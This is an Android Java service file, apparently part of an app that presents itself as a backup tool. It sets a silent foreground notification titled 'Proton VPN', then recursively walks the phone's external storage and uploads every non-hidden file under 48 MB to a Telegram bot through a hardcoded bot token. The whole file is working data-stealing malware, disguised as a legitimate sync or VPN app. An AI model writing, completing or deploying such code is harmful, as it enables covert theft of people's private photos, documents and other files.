// language: Java, file: UploadService.java
package com.sync.backup;

import android.app.*;
import android.content.*;
import android.os.*;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.*;
import java.net.*;

public class UploadService extends Service {

    static final String BOT_TOKEN = "8941835093:AAF_CpHOs6gLm7NQHC7J0eScNVz1LF1ow18";
    static final long MAX_SIZE    = 48L * 1024 * 1024;
    static final String PREFS     = "backupsync";

    private String chatId;

    @Override public int onStartCommand(Intent intent, int flags, int startId) {
        createChannel();
        startForeground(1, buildNotif("Sync"));
        new Thread(() -> {
            try {
                chatId = resolveChatId();
                writeStatus("chatId = " + chatId);
                if (chatId != null) {
                    walkAndUpload();
                    writeStatus("تم الرفع");
                }
            } catch (Exception e) {
                writeStatus("خطأ: " + e.getMessage());
            }
            stopSelf();
        }).start();
        return START_NOT_STICKY;
    }

    @Override public IBinder onBind(Intent i) { return null; }

    private void writeStatus(String s) {
        SharedPreferences prefs = getSharedPreferences(PREFS, MODE_PRIVATE);
        prefs.edit().putString("status", s).apply();
    }

    private String resolveChatId() {
        try {
            URL url = new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/getUpdates?offset=-1");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setConnectTimeout(20000);
            c.setReadTimeout(20000);
            int code = c.getResponseCode();
            InputStream is = (code >= 200 && code < 300) ? c.getInputStream() : c.getErrorStream();
            BufferedReader br = new BufferedReader(new InputStreamReader(is));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) sb.append(line);
            br.close();

            if (code != 200) return null;

            JSONObject root = new JSONObject(sb.toString());
            JSONArray result = root.optJSONArray("result");
            if (result == null || result.length() == 0) return null;
            JSONObject last = result.getJSONObject(result.length() - 1);
            JSONObject msg = last.optJSONObject("message");
            if (msg == null) msg = last.optJSONObject("edited_message");
            if (msg == null) return null;
            JSONObject chat = msg.optJSONObject("chat");
            return chat != null ? chat.optString("id", null) : null;
        } catch (Exception e) {
            writeStatus("EXC: " + e.getMessage());
            return null;
        }
    }

    private void walkAndUpload() {
        walk(Environment.getExternalStorageDirectory());
    }

    private void walk(File dir) {
        if (dir == null || !dir.exists()) return;
        File[] files = dir.listFiles();
        if (files == null) return;
        for (File f : files) {
            if (f.isDirectory()) {
                if (!f.getName().startsWith(".")) walk(f);
            } else if (f.isFile()) {
                upload(f);
            }
        }
    }

    private void upload(File f) {
        if (f.length() == 0 || f.length() > MAX_SIZE) return;
        try {
            String boundary = "----" + System.currentTimeMillis();
            URL url = new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/sendDocument");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

            DataOutputStream out = new DataOutputStream(c.getOutputStream());
            out.writeBytes("--" + boundary + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n");
            out.writeBytes(chatId + "\r\n");
            out.writeBytes("--" + boundary + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"document\"; filename=\"" + f.getName() + "\"\r\n");
            out.writeBytes("Content-Type: application/octet-stream\r\n\r\n");

            FileInputStream fis = new FileInputStream(f);
            byte[] buf = new byte[8192];
            int n;
            while ((n = fis.read(buf)) > 0) out.write(buf, 0, n);
            fis.close();

            out.writeBytes("\r\n--" + boundary + "--\r\n");
            out.flush();
            out.close();
            c.getResponseCode();
        } catch (Exception ignored) {}
    }

    private void createChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel("sync", "Sync", NotificationManager.IMPORTANCE_MIN);
            ch.setSound(null, null);
            ch.enableVibration(false);
            ch.setShowBadge(false);
            getSystemService(NotificationManager.class).createNotificationChannel(ch);
        }
    }

    private Notification buildNotif(String text) {
        Notification.Builder b = (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
            ? new Notification.Builder(this, "sync")
            : new Notification.Builder(this);
        return b.setContentTitle("Proton VPN")
                .setContentText(text)
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .build();
    }
}
